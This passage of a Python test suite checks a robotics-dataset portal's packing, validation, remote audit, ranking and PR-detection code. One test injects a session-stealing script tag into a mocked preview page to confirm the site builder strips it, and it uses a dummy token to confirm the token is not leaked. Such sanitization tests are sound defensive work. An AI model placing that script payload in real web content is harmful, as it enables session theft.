            self.assertEqual(staged_report["storage_format"], "parquet")
            shards_meta = staged_report["parquet_shards"]
            self.assertEqual(sum(int(s["episodes"]) for s in shards_meta), 2)
            self.assertTrue(all(int(s["episodes"]) > 0 and int(s["images"]) > 0 for s in shards_meta))
            root_tree = json.dumps([
                {"path": "data", "type": "directory"},
                {"path": "contract.json", "type": "file"},
                {"path": preview_path.name, "type": "file"},
            ])
            good_data_tree = json.dumps([
                {"path": s["path"], "type": "file", "lfs": {"oid": s["sha256"]}}
                for s in shards_meta
            ])
            with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                fetch.side_effect = [
                    io.BytesIO(b'{"private": false}'),
                    io.BytesIO(root_tree.encode()),
                    io.BytesIO(good_data_tree.encode()),
                    io.BytesIO(preview_path.read_bytes()),
                ]
                remote_ok = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=True)
                self.assertEqual(remote_ok["status"], "PASS", remote_ok)
                self.assertTrue(remote_ok["hf_remote_verification"]["parquet_sha256_match"])
                self.assertEqual(remote_ok["hf_remote_verification"]["parquet_shards_found"], 2)

            bad_sha_tree = json.dumps([
                {"path": s["path"], "type": "file", "lfs": {"oid": "0" * 64}}
                for s in shards_meta
            ])
            with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                fetch.side_effect = [
                    io.BytesIO(b'{"private": false}'),
                    io.BytesIO(root_tree.encode()),
                    io.BytesIO(bad_sha_tree.encode()),
                    io.BytesIO(preview_path.read_bytes()),
                ]
                remote_bad = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=True)
                self.assertEqual(remote_bad["status"], "FAIL")
                self.assertFalse(remote_bad["hf_remote_verification"]["parquet_sha256_match"])

            mixed_root_tree = json.dumps([
                {"path": "data", "type": "directory"},
                {"path": "rollouts.jsonl", "type": "file"},
                {"path": "contract.json", "type": "file"},
                {"path": preview_path.name, "type": "file"},
            ])
            with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                fetch.side_effect = [
                    io.BytesIO(b'{"private": false}'),
                    io.BytesIO(mixed_root_tree.encode()),
                    io.BytesIO(good_data_tree.encode()),
                    io.BytesIO(preview_path.read_bytes()),
                ]
                remote_mixed = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=True)
                self.assertEqual(remote_mixed["status"], "PASS", remote_mixed)
                self.assertTrue(any("mixes loose rollouts.jsonl/frames" in w for w in remote_mixed["warnings"]))

    def test_parquet_corrupt_embedded_image_fails_validation(self) -> None:
        from datakit.scripts.parquet_io import build_arrow_schema, pack_dataset_to_parquet, pyarrow_available

        if not pyarrow_available():
            self.skipTest("pyarrow not installed")

        import pyarrow as pa
        import pyarrow.parquet as pq

        with tempfile.TemporaryDirectory(prefix="sharerua_test_pq_badimg_") as td:
            td_p = Path(td)
            staging = self._clone_example(td_p, "staging", {"is_example": False, "training_eligible": True})
            hf_dir = td_p / "hf_dataset"
            pack_dataset_to_parquet(staging, hf_dir)
            for fname in ("contract.json", "submission.json"):
                shutil.copy2(staging / fname, hf_dir / fname)

            shard = next((hf_dir / "data").glob("*.parquet"))
            rows = pq.read_table(shard).to_pylist()
            rows[0]["images"][0]["bytes"] = b"not-a-valid-image"
            pq.write_table(pa.Table.from_pylist(rows, schema=build_arrow_schema()), shard, compression="zstd")

            rep = validate_dataset(hf_dir, write_report=False)
            self.assertEqual(rep["status"], "FAIL")
            self.assertTrue(any("corrupt embedded image" in e for e in rep["errors"]), rep["errors"])

    def test_custom_adapter_tier_pack_audit_and_catalog(self) -> None:
        from portal.scripts.build_site import build_site_catalog

        with tempfile.TemporaryDirectory(prefix="sharerua_test_custom_tier_") as td:
            td_p = Path(td)
            fake_repo = td_p / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            (fake_repo / "portal" / "site").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            slug_root = td_p / "custom_lab_lerobot"
            staging = self._clone_example(
                slug_root,
                "staging",
                {
                    "slug": "custom_lab_lerobot",
                    "is_example": False,
                    "review_html_path": None,
                    "dataset_split": "train",
                    "training_eligible": True,
                    "hf_dataset_id": "custom-lab/existing-lerobot-v1",
                },
            )

            # 1. Missing converter.py must be rejected by pack_submission --format custom_adapter
            with self.assertRaises(FileNotFoundError):
                pack_submission(
                    slug_root,
                    repo_root=fake_repo,
                    output_format="custom_adapter",
                    max_review_episodes=2,
                )

            # 2. Adding converter.py succeeds with sample_verified scope & zero HF re-upload requirement
            (staging / "converter.py").write_text("# reproducible adapter\nprint('ok')\n", encoding="utf-8")
            contrib_dir = pack_submission(
                slug_root,
                repo_root=fake_repo,
                output_format="custom_adapter",
                max_review_episodes=2,
            )
            self.assertTrue((contrib_dir / "converter.py").exists())
            rep = json.loads((contrib_dir / "validation_report.json").read_text(encoding="utf-8"))
            self.assertEqual(rep["storage_format"], "custom_adapter")
            self.assertEqual(rep["validation_scope"], "sample_verified")
            preview_path = staging / "existing-lerobot-v1.html"
            self.assertTrue(preview_path.exists())
            self.assertFalse((slug_root / "pr_attachments" / "existing-lerobot-v1.zip").exists())
            body = (slug_root / "pr_attachments" / "PR_DESCRIPTION.md").read_text()
            self.assertIn("converter.py", body)
            self.assertIn("build_review.py", body)
            self.assertNotIn("existing-lerobot-v1.zip", body)

            # 3. Remote HF audit PASSES on a public custom HF repo without rollouts.jsonl / data/*.parquet / root HTML
            custom_tree = json.dumps([
                {"path": "README.md", "type": "file"},
                {"path": "meta", "type": "directory"},
                {"path": "videos", "type": "directory"},
            ])
            with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                fetch.side_effect = [io.BytesIO(b'{"private": false}'), io.BytesIO(custom_tree.encode())]
                remote_ok = audit_contribution(
                    contrib_dir, repo_root=fake_repo, verify_hf=True, review_html_path=preview_path
                )
                self.assertEqual(remote_ok["status"], "PASS", remote_ok)
                self.assertEqual(remote_ok["storage_format"], "custom_adapter")
                self.assertEqual(remote_ok["validation_scope"], "sample_verified")

            with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                fetch.side_effect = [io.BytesIO(b'{"private": false}'), io.BytesIO(custom_tree.encode())]
                unhosted = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=True)
                self.assertEqual(unhosted["status"], "PASS", unhosted)
                self.assertIsNone(unhosted["hf_review_url"])
                self.assertTrue(any("--review-html" in warning for warning in unhosted["warnings"]))

            # 4. Private HF repo still FAILS
            with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                fetch.side_effect = [io.BytesIO(b'{"private": true}'), io.BytesIO(custom_tree.encode())]
                remote_priv = audit_contribution(
                    contrib_dir, repo_root=fake_repo, verify_hf=True, review_html_path=preview_path
                )
                self.assertEqual(remote_priv["status"], "FAIL")

            # 5. Catalog exposes storage_format, validation_scope, and converter_url
            cat = build_site_catalog(fake_repo, fetch_reviews=False)
            entry = next(d for d in cat["datasets"] if d["slug"] == "custom_lab_lerobot")
            self.assertEqual(entry["storage_format"], "custom_adapter")
            self.assertEqual(entry["validation_scope"], "sample_verified")
            self.assertTrue(entry["has_converter"])
            self.assertTrue(entry["converter_url"].endswith("/contributions/custom_lab_lerobot/converter.py"))

            # 6. Deleting converter.py from PR dir causes audit_contribution to FAIL
            (contrib_dir / "converter.py").unlink()
            bad_audit = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=False, review_html_path=preview_path)
            self.assertEqual(bad_audit["status"], "FAIL")
            self.assertTrue(any("converter.py" in e for e in bad_audit["errors"]), bad_audit["errors"])

    def test_private_hf_staging_token_and_toggle(self) -> None:
        import os
        from portal.scripts.audit_pr import format_audit_markdown
        from portal.scripts.build_site import build_site_catalog

        with tempfile.TemporaryDirectory(prefix="sharerua_test_priv_hf_") as td:
            td_p = Path(td)
            fake_repo = td_p / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            (fake_repo / "portal" / "site").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            slug_root = td_p / "priv_lab_demo"
            staging = self._clone_example(
                slug_root,
                "staging",
                {
                    "slug": "priv_lab_demo",
                    "is_example": False,
                    "review_html_path": None,
                    "dataset_split": "eval",
                    "training_eligible": False,
                    "hf_dataset_id": "shareRUA/private-internal-demo",
                },
            )
            contrib_dir = pack_submission(
                slug_root,
                repo_root=fake_repo,
                output_format="legacy_jsonl",
                max_review_episodes=2,
            )
            preview_path = staging / "private-internal-demo.html"
            preview_bytes = preview_path.read_bytes()
            sha = json.loads((contrib_dir / "validation_report.json").read_text(encoding="utf-8"))["hashes"]["rollouts_jsonl_sha256"]
            tree = json.dumps([
                {"path": "rollouts.jsonl", "type": "file", "lfs": {"oid": sha}},
                {"path": "contract.json", "type": "file"},
                {"path": preview_path.name, "type": "file"},
            ])

            # 1. Default strict mode MUST FAIL on private HF repo even with HF_TOKEN
            with patch.dict(os.environ, {"HF_TOKEN": "hf_test_secret_123", "SHARERUA_ALLOW_PRIVATE_HF": ""}, clear=False):
                with patch("portal.scripts.audit_pr.urllib.request.urlopen") as fetch:
                    fetch.side_effect = [
                        io.BytesIO(b'{"private": true}'),
                        io.BytesIO(tree.encode()),
                        io.BytesIO(preview_bytes),
                    ]
                    strict_res = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=True)
                    self.assertEqual(strict_res["status"], "FAIL")
                    self.assertTrue(any("marked private" in e for e in strict_res["errors"]), strict_res["errors"])

            # 2. Pre-launch internal staging mode sends Bearer token on all 3 requests, PASSES with warning, and never leaks token
            with patch.dict(
                os.environ,
                {"HF_TOKEN": "hf_test_secret_123", "SHARERUA_ALLOW_PRIVATE_HF": "true"},
                clear=False,
            ):
                seen_auth: list[str | None] = []

                def _fake_open(req, timeout=15):
                    seen_auth.append(req.get_header("Authorization"))
                    url = req.full_url
                    if url.endswith("/api/datasets/shareRUA/private-internal-demo"):
                        return io.BytesIO(b'{"private": true}')
                    if "/tree/main" in url:
                        return io.BytesIO(tree.encode())
                    return io.BytesIO(preview_bytes)

                with patch("portal.scripts.audit_pr.urllib.request.urlopen", side_effect=_fake_open):
                    staged_res = audit_contribution(contrib_dir, repo_root=fake_repo, verify_hf=True)
                    self.assertEqual(staged_res["status"], "PASS", staged_res)
                    self.assertTrue(staged_res["hf_remote_verification"]["private_allowed_by_staging"])
                    self.assertEqual(seen_auth, ["Bearer hf_test_secret_123"] * 3)
                    self.assertTrue(any("currently private" in w for w in staged_res["warnings"]), staged_res["warnings"])
                    self.assertNotIn("hf_test_secret_123", json.dumps(staged_res))
                    self.assertNotIn("hf_test_secret_123", format_audit_markdown(staged_res))

                # 3. build_site.py --fetch-reviews also attaches Bearer token for private preview HTML
                site_auth: list[str | None] = []

                def _fake_site_open(req, timeout=30):
                    site_auth.append(req.get_header("Authorization"))
                    return io.BytesIO(preview_bytes + b"<script>stealSession()</script>")

                with patch("portal.scripts.build_site.urllib.request.urlopen", side_effect=_fake_site_open):
                    cat = build_site_catalog(fake_repo, fetch_reviews=True)
                    entry = next(d for d in cat["datasets"] if d["slug"] == "priv_lab_demo")
                    self.assertEqual(entry["review_url"], "reviews/priv_lab_demo.html")
                    self.assertEqual(site_auth, ["Bearer hf_test_secret_123"])
                    published = (fake_repo / "portal" / "site" / "reviews" / "priv_lab_demo.html").read_text(encoding="utf-8")
                    self.assertIn("data:image/", published)
                    self.assertNotIn("stealSession", published)

    def test_hf_dataset_card_clean_opening_and_keep_readme(self) -> None:
        from datakit.scripts.pack_submission import render_hf_dataset_card

        with tempfile.TemporaryDirectory(prefix="sharerua_test_card_") as td:
            td_p = Path(td)
            fake_repo = td_p / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            slug_root = td_p / "card_demo"
            staging = self._clone_example(
                slug_root,
                "staging",
                {
                    "slug": "card_demo",
                    "is_example": False,
                    "review_html_path": None,
                    "summary": "Clean RoboDojo dual-arm trajectories for evaluation.",
                    "holdout_statement": "Clean RoboDojo dual-arm trajectories for evaluation.",
                    "hf_dataset_id": "demo-org/clean-card-v1",
                },
            )
            sub = json.loads((staging / "submission.json").read_text(encoding="utf-8"))
            con = json.loads((staging / "contract.json").read_text(encoding="utf-8"))
            rep = validate_dataset(staging, write_report=False)
            card = render_hf_dataset_card(sub, con, rep)

            # Summary is not duplicated by an identical holdout_statement
            self.assertEqual(card.count("Clean RoboDojo dual-arm trajectories for evaluation."), 1)
            # Quickstart appears before collapsible ShareRUA Index Metadata
            self.assertLess(card.index("## Quickstart"), card.index("ShareRUA Index Metadata"))
            self.assertIn("<details>", card)
            self.assertIn("dataset%3Acard_demo", card)
            self.assertIn("category%3Adataset-verification", card)
            # No defensive boilerplate in the opening
            opening = card[: card.index("## Quickstart")]
            self.assertNotIn("holdout_verified", opening)
            self.assertNotIn("ShareRUA Validation", opening)

            # --keep-readme preserves an author-written README.md
            custom_md = "# My Custom Handcrafted README\n\nEverything I want to say.\n"
            (staging / "README.md").write_text(custom_md, encoding="utf-8")
            pack_submission(
                slug_root,
                repo_root=fake_repo,
                output_format="legacy_jsonl",
                max_review_episodes=2,
                keep_readme=True,
            )
            self.assertEqual((staging / "README.md").read_text(encoding="utf-8"), custom_md)

    def test_ranking_pioneer_superseded_and_organizations(self) -> None:
        import math
        from portal.scripts.build_site import (
            RANKING_SCHEMA_VERSION,
            SCENE_PIONEER_EPISODE_LIMIT,
            build_site_catalog,
            compute_dataset_score,
        )

        # 1. Direct unit checks on compute_dataset_score value ordering
        real_orig = compute_dataset_score(
            {
                "episodes": 200,
                "supervised_turns": 1600,
                "unique_layouts": 100,
                "source_suite": "RealWorld",
                "benchmark_id": "real_franka",
                "contribution_type": "new_dataset",
                "data_origin": "teleop_demo",
                "source_track": "offline_demo_converted",
                "outcome_tier": "success_complete",
                "cot_source": "retrospective_synthetic",
                "storage_format": "parquet",
            },
            pioneer_eps=200,
        )
        real_partial = compute_dataset_score(
            {
                "episodes": 200,
                "supervised_turns": 1600,
                "unique_layouts": 100,
                "source_suite": "RealWorld",
                "benchmark_id": "real_franka",
                "contribution_type": "new_dataset",
                "data_origin": "teleop_demo",
                "source_track": "offline_demo_converted",
                "outcome_tier": "goal_directed_partial",
                "cot_source": "retrospective_synthetic",
                "storage_format": "parquet",
            },
            pioneer_eps=200,
        )
        big_public_sim = compute_dataset_score(
            {
                "episodes": 3000,
                "supervised_turns": 24000,
                "unique_layouts": 300,
                "source_suite": "Simulation",
                "benchmark_id": "libero",
                "contribution_type": "public_dataset_conversion",
                "data_origin": "public_dataset_conversion",
                "source_track": "offline_demo_converted",
                "cot_source": "none",
                "storage_format": "parquet",
            },
            pioneer_eps=0,
        )
        custom_adapter = compute_dataset_score(
            {
                "episodes": 500,
                "supervised_turns": 4000,
                "unique_layouts": 200,
                "source_suite": "Simulation",
                "benchmark_id": "libero",
                "contribution_type": "new_dataset",
                "data_origin": "evaluation_rollout",
                "source_track": "native_agentic",
                "cot_source": "native",
                "storage_format": "custom_adapter",
                "validation_scope": "sample_verified",
            },
            pioneer_eps=500,
        )
        self.assertGreater(real_orig["score"], big_public_sim["score"])
        self.assertGreater(real_orig["score"], real_partial["score"])
        self.assertEqual(real_orig["pioneer_multiplier"], 1.5)
        self.assertEqual(custom_adapter["pioneer_episodes"], 0)
        self.assertEqual(custom_adapter["pioneer_multiplier"], 1.0)
        self.assertLess(custom_adapter["score"], 50.0)

        # 2. End-to-end build_site_catalog checks: pioneer window, superseded hygiene, multi-author & orgs
        with tempfile.TemporaryDirectory(prefix="sharerua_test_rank_") as td:
            fake_repo = Path(td) / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            (fake_repo / "portal" / "site").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            base_contract = json.loads((EXAMPLE_DIR / "contract.json").read_text(encoding="utf-8"))

            def _add_contrib(
                slug: str,
                *,
                benchmark_id: str,
                submitted_at: str,
                episodes: int,
                turns: int,
                layouts: int,
                contributors: list[dict],
                contribution_type: str = "new_dataset",
                data_origin: str = "evaluation_rollout",
                source_track: str = "native_agentic",
                cot_source: str = "native",
                storage_format: str = "parquet",
                validation_scope: str = "full",
            ) -> None:
                cdir = fake_repo / "contributions" / slug
                cdir.mkdir(parents=True)
                sub = {
                    "schema_version": "sharerua.submission.v1",
                    "slug": slug,
                    "title": f"Dataset {slug}",
                    "summary": f"Summary {slug}",
                    "benchmark_id": benchmark_id,
                    "contribution_type": contribution_type,
                    "source_track": source_track,
                    "cot_source": cot_source,
                    "dataset_split": "train",
                    "training_eligible": True,
                    "is_example": False,
                    "hf_dataset_id": f"demo/{slug}",
                    "license": "MIT",
                    "submitted_at": submitted_at,
                    "contributors": contributors,
                    "dataset_meta": {
                        "data_origin": data_origin,
                        "rollout_method": "test_method",
                        "cot_pattern": "stepwise_visual_cot",
                    },
                }
                rep = {
                    "status": "PASS",
                    "storage_format": storage_format,
                    "validation_scope": validation_scope,
                    "stats": {
                        "episodes": episodes,
                        "supervised_turns": turns,
                        "image_references": turns * 2,
                        "unique_tasks": 10,
                        "unique_layouts": layouts,
                    },
                }
                (cdir / "submission.json").write_text(json.dumps(sub, indent=2), encoding="utf-8")
                (cdir / "validation_report.json").write_text(json.dumps(rep, indent=2), encoding="utf-8")
                (cdir / "contract.json").write_text(json.dumps(base_contract, indent=2), encoding="utf-8")

            # Scene 1 (robodojo): 600 -> 800 (straddles 1,000) -> 500 (post-pioneer)
            _add_contrib(
                "rd_pioneer_1",
                benchmark_id="robodojo",
                submitted_at="2026-12-01",
                episodes=600,
                turns=4800,
                layouts=120,
                contributors=[{"name": "Pioneer One", "github": "pioneer1", "affiliation": "Alpha Lab"}],
            )
            _add_contrib(
                "rd_pioneer_2",
                benchmark_id="robodojo",
                submitted_at="2026-12-02",
                episodes=800,
                turns=6400,
                layouts=160,
                contributors=[{"name": "Pioneer Two", "github": "pioneer2", "affiliation": "Beta Lab"}],
            )
            _add_contrib(
                "rd_post_3",
                benchmark_id="robodojo",
                submitted_at="2026-12-03",
                episodes=500,
                turns=4000,
                layouts=100,
                contributors=[{"name": "Post Three", "github": "post3", "affiliation": "Gamma Lab"}],
            )

            # Scene 2 (libero): Custom + Adapter arrives earlier, must NOT consume libero's pioneer window
            _add_contrib(
                "lib_custom_early",
                benchmark_id="libero",
                submitted_at="2026-11-15",
                episodes=20,
                turns=160,
                layouts=10,
                contributors=[{"name": "Custom Owner", "github": "custom_u", "affiliation": ""}],
                storage_format="custom_adapter",
                validation_scope="sample_verified",
            )
            # Multi-author (4 co-authors in one lab) full dataset on libero
            _add_contrib(
                "lib_team_full",
                benchmark_id="libero",
                submitted_at="2026-12-04",
                episodes=400,
                turns=3200,
                layouts=80,
                contributors=[
                    {"name": f"Team Member {i}", "github": f"tm{i}", "affiliation": "Quad Lab"}
                    for i in range(1, 5)
                ],
            )

            # Scene 3 (calvin): v1 superseded by v2 (cross-lab replacement)
            _add_contrib(
                "calvin_v1",
                benchmark_id="calvin",
                submitted_at="2026-11-20",
                episodes=300,
                turns=2400,
                layouts=60,
                contributors=[{"name": "Original Alice", "github": "alice", "affiliation": "Orig Lab"}],
            )
            _add_contrib(
                "calvin_v2",
                benchmark_id="calvin",
                submitted_at="2026-12-05",
                episodes=320,
                turns=2560,
                layouts=64,
                contribution_type="replacement_dataset",
                contributors=[
                    {"name": "Fixer Bob", "github": "bob", "affiliation": "Fix Lab A"},
                    {"name": "Fixer Carol", "github": "carol", "affiliation": "Fix Lab B"},
                ],
            )

            (fake_repo / "portal" / "registry" / "verified.json").write_text(
                json.dumps(
                    {
                        "schema_version": "sharerua.verified.v1",
                        "collection_url": "https://huggingface.co/shareRUA",
                        "entries": {
                            "calvin_v1": {
                                "in_sharerua_collection": False,
                                "superseded_by": "calvin_v2",
                            }
                        },
                    },
                    indent=2,
                ),
                encoding="utf-8",
            )

            cat = build_site_catalog(fake_repo, fetch_reviews=False)
            self.assertEqual(cat["ranking_policy"]["schema_version"], RANKING_SCHEMA_VERSION)
            self.assertEqual(cat["ranking_policy"]["scene_pioneer_episode_limit"], SCENE_PIONEER_EPISODE_LIMIT)

            ds_by_slug = {d["slug"]: d for d in cat["datasets"]}
            # Pioneer window verification on robodojo
            self.assertEqual(ds_by_slug["rd_pioneer_1"]["pioneer_episodes"], 600)
            self.assertEqual(ds_by_slug["rd_pioneer_1"]["pioneer_multiplier"], 1.5)
            self.assertTrue(ds_by_slug["rd_pioneer_1"]["is_scene_pioneer"])
            self.assertEqual(ds_by_slug["rd_pioneer_2"]["pioneer_episodes"], 400)
            self.assertEqual(ds_by_slug["rd_pioneer_2"]["pioneer_multiplier"], 1.25)
            self.assertTrue(ds_by_slug["rd_pioneer_2"]["is_scene_pioneer"])
            self.assertEqual(ds_by_slug["rd_post_3"]["pioneer_episodes"], 0)
            self.assertEqual(ds_by_slug["rd_post_3"]["pioneer_multiplier"], 1.0)
            self.assertFalse(ds_by_slug["rd_post_3"]["is_scene_pioneer"])

            # Custom + Adapter did NOT consume libero pioneer budget
            self.assertEqual(ds_by_slug["lib_custom_early"]["pioneer_episodes"], 0)
            self.assertEqual(ds_by_slug["lib_team_full"]["pioneer_episodes"], 400)
            self.assertEqual(ds_by_slug["lib_team_full"]["pioneer_multiplier"], 1.5)

            # Superseded dataset excluded from active totals, pioneer window, and active score
            self.assertTrue(ds_by_slug["calvin_v1"]["is_superseded"])
            self.assertEqual(ds_by_slug["calvin_v1"]["ranking_score"], 0.0)
            self.assertEqual(ds_by_slug["calvin_v1"]["pioneer_episodes"], 0)
            self.assertEqual(ds_by_slug["calvin_v2"]["pioneer_episodes"], 320)
            self.assertEqual(ds_by_slug["calvin_v2"]["pioneer_multiplier"], 1.5)

            expected_active_eps = 600 + 800 + 500 + 20 + 400 + 320  # calvin_v1 (300) NOT counted
            self.assertEqual(cat["summary"]["community_datasets"], 6)
            self.assertEqual(cat["summary"]["community_episodes"], expected_active_eps)
            self.assertEqual(cat["dashboard"]["community"]["totals"]["episodes"], expected_active_eps)

            # Alice keeps permanent Contributors Wall record without double-counting volume
            c_by_gh = {c["github"]: c for c in cat["contributors"]}
            self.assertIn("alice", c_by_gh)
            self.assertEqual(c_by_gh["alice"]["datasets"], 0)
            self.assertEqual(c_by_gh["alice"]["episodes"], 0)
            self.assertEqual(c_by_gh["alice"]["contribution_score"], 0.0)
            self.assertEqual(c_by_gh["alice"]["historical_superseded_datasets"], 1)

            # Multi-author 1/sqrt(4) individual share vs single-count Organization aggregation
            team_ds_score = ds_by_slug["lib_team_full"]["ranking_score"]
            self.assertAlmostEqual(c_by_gh["tm1"]["contribution_score"], round(team_ds_score / 2.0, 2), places=2)
            org_by_name = {o["affiliation"]: o for o in cat["organizations"]}
            self.assertEqual(org_by_name["Quad Lab"]["datasets"], 1)
            self.assertEqual(org_by_name["Quad Lab"]["episodes"], 400)
            self.assertEqual(org_by_name["Quad Lab"]["member_count"], 4)
            self.assertAlmostEqual(org_by_name["Quad Lab"]["contribution_score"], team_ds_score, places=2)

            # Cross-lab 1/sqrt(2) split + blank affiliation fallback
            calvin_v2_score = ds_by_slug["calvin_v2"]["ranking_score"]
            self.assertAlmostEqual(
                org_by_name["Fix Lab A"]["contribution_score"],
                round(calvin_v2_score / math.sqrt(2.0), 2),
                places=2,
            )
            self.assertIn("Independent Contributors", org_by_name)

    def test_pr_auto_detection_and_override(self) -> None:
        import subprocess
        from portal.scripts.build_site import build_site_catalog

        with tempfile.TemporaryDirectory(prefix="sharerua_test_pr_") as td:
            fake_repo = Path(td) / "repo"
            (fake_repo / "contributions").mkdir(parents=True)
            (fake_repo / "portal" / "site").mkdir(parents=True)
            shutil.copytree(REPO_ROOT / "portal" / "registry", fake_repo / "portal" / "registry")

            def _git(*args: str) -> None:
                subprocess.run(
                    ["git", "-C", str(fake_repo), *args],
                    check=True,
                    capture_output=True,
                    text=True,
                )

            _git("init", "-b", "main")
            _git("config", "user.name", "Test Bot")
            _git("config", "user.email", "test@example.com")
            (fake_repo / "README.md").write_text("# Test Repo\n", encoding="utf-8")
            _git("add", "README.md")
            _git("commit", "-m", "chore: init")

            base_contract = json.loads((EXAMPLE_DIR / "contract.json").read_text(encoding="utf-8"))

            def _write_contrib(slug: str, *, is_example: bool = False) -> Path:
                cdir = fake_repo / "contributions" / slug
                cdir.mkdir(parents=True, exist_ok=True)
                sub = {
                    "schema_version": "sharerua.submission.v1",
                    "slug": slug,
                    "title": f"Dataset {slug}",
                    "summary": f"Summary {slug}",
                    "benchmark_id": "robodojo",
                    "contribution_type": "new_dataset",
                    "source_track": "native_agentic",
                    "cot_source": "native",
                    "dataset_split": "example" if is_example else "train",
                    "training_eligible": not is_example,
                    "is_example": is_example,
                    "hf_dataset_id": f"demo/{slug}",
                    "license": "MIT",
                    "submitted_at": "2026-12-10",
                    "contributors": [{"name": "Alice", "github": "alice", "affiliation": "Lab"}],
                    "dataset_meta": {
                        "data_origin": "evaluation_rollout",
                        "rollout_method": "test_method",
                        "cot_pattern": "stepwise_visual_cot",
                    },
                }
                rep = {
                    "status": "PASS",
                    "storage_format": "parquet",
                    "validation_scope": "full",
                    "stats": {
                        "episodes": 10,
                        "supervised_turns": 80,
                        "image_references": 160,
                        "unique_tasks": 2,
                        "unique_layouts": 5,
                    },
                }
                (cdir / "submission.json").write_text(json.dumps(sub, indent=2), encoding="utf-8")
                (cdir / "validation_report.json").write_text(json.dumps(rep, indent=2), encoding="utf-8")
                (cdir / "contract.json").write_text(json.dumps(base_contract, indent=2), encoding="utf-8")
                return cdir

            # 1. Merge-commit PR #42 (with noisy branch commit + later follow-up squash PR #88)
            _git("checkout", "-b", "feat/merge-demo")
            c1 = _write_contrib("merge_demo")
            _git("add", str(c1))
            _git("commit", "-m", "add merge_demo (refs #7)")
            _git("checkout", "main")
            _git("merge", "--no-ff", "feat/merge-demo", "-m", "Merge pull request #42 from alice/feat-merge")
            sub1 = json.loads((c1 / "submission.json").read_text(encoding="utf-8"))
            sub1["summary"] = "Tweaked summary"
            (c1 / "submission.json").write_text(json.dumps(sub1, indent=2), encoding="utf-8")
            _git("add", str(c1 / "submission.json"))
            _git("commit", "-m", "fix(data): tweak summary (#88)")

            # 2. Squash-merge PR #43 (with later merge-commit PR #91 touching it)
            c2 = _write_contrib("squash_demo")
            _git("add", str(c2))
            _git("commit", "-m", "feat(data): add squash demo (#43)")
            _git("checkout", "-b", "fix/squash-demo")
            sub2 = json.loads((c2 / "submission.json").read_text(encoding="utf-8"))
            sub2["summary"] = "Updated squash summary"
            (c2 / "submission.json").write_text(json.dumps(sub2, indent=2), encoding="utf-8")
            _git("add", str(c2 / "submission.json"))
            _git("commit", "-m", "fix summary")
            _git("checkout", "main")
            _git("merge", "--no-ff", "fix/squash-demo", "-m", "Merge pull request #91 from bob/fix-squash")

            # 3. Explicit verified.json override beats git history
            c3 = _write_contrib("override_demo")
            _git("add", str(c3))
            _git("commit", "-m", "feat(data): add override demo (#12)")

            # 4. Example dataset must keep pr_number/pr_url as None even if merged via PR
            c4 = _write_contrib("example_demo", is_example=True)
            _git("add", str(c4))
            _git("commit", "-m", "feat(data): add example demo (#55)")

            (fake_repo / "portal" / "registry" / "verified.json").write_text(
                json.dumps(
                    {
                        "schema_version": "sharerua.verified.v1",
                        "collection_url": "https://huggingface.co/shareRUA",
                        "entries": {
                            "override_demo": {
                                "in_sharerua_collection": True,
                                "pr_number": 99,
                            }
                        },
                    },
                    indent=2,
                ),
                encoding="utf-8",
            )

            cat = build_site_catalog(fake_repo, fetch_reviews=False)
            ds = {d["slug"]: d for d in cat["datasets"]}

            self.assertEqual(ds["merge_demo"]["pr_number"], 42)
            self.assertEqual(ds["merge_demo"]["pr_url"], "https://github.com/rua-index/ShareRUA/pull/42")
            self.assertEqual(ds["squash_demo"]["pr_number"], 43)
            self.assertEqual(ds["squash_demo"]["pr_url"], "https://github.com/rua-index/ShareRUA/pull/43")
            self.assertEqual(ds["override_demo"]["pr_number"], 99)
            self.assertEqual(ds["override_demo"]["pr_url"], "https://github.com/rua-index/ShareRUA/pull/99")
            self.assertIsNone(ds["example_demo"]["pr_number"])
            self.assertIsNone(ds["example_demo"]["pr_url"])

    def _build_tool_calling_dataset(self, root: Path, *, duplicate_window_sup: bool = False) -> Path:
        dst = root / "tool_demo"
        shutil.copytree(EXAMPLE_DIR, dst)
        con = json.loads((dst / "contract.json").read_text(encoding="utf-8"))
        con["execution_paradigm"] = "code_as_policy"
        con["runtime_spec"] = {
            "sandbox_type": "python_repl_stateful",
            "helper_symbols": ["move_ee", "gripper", "capture"],
            "harness_guards": ["workspace_bounds"],
            "action_granularity": "program_block",
            "active_vision_tools": True,
        }
        (dst / "contract.json").write_text(json.dumps(con, indent=2) + "\n", encoding="utf-8")

        sub = json.loads((dst / "submission.json").read_text(encoding="utf-8"))
        sub.update(
            {
                "slug": "tool_demo_cap",
                "title": "Tool-Calling & Code Sandbox Demo",
                "is_example": False,
                "source_track": "native_agentic",
                "cot_source": "native",
                "hf_dataset_id": "demo-org/tool-demo-cap",
                "contributors": [{"name": "Alice Test", "github": "alicetest", "affiliation": "Test Lab"}],
            }
        )
        sub["dataset_meta"].update(
            {
                "data_origin": "evaluation_rollout",
                "rollout_method": "starroboharness_code_mode",
                "cot_pattern": "tool_use_trace",
                "execution_paradigm": "code_as_policy",
                "trace_fidelity": "sanitized_native",
                "policy_or_agent": "TestCodeAgent",
                "environment": "libero",
                "task_families": ["cup_place"],
            }
        )
        (dst / "submission.json").write_text(json.dumps(sub, indent=2) + "\n", encoding="utf-8")

        tools = [
            {
                "type": "function",
                "function": {
                    "name": "image_zoom_in",
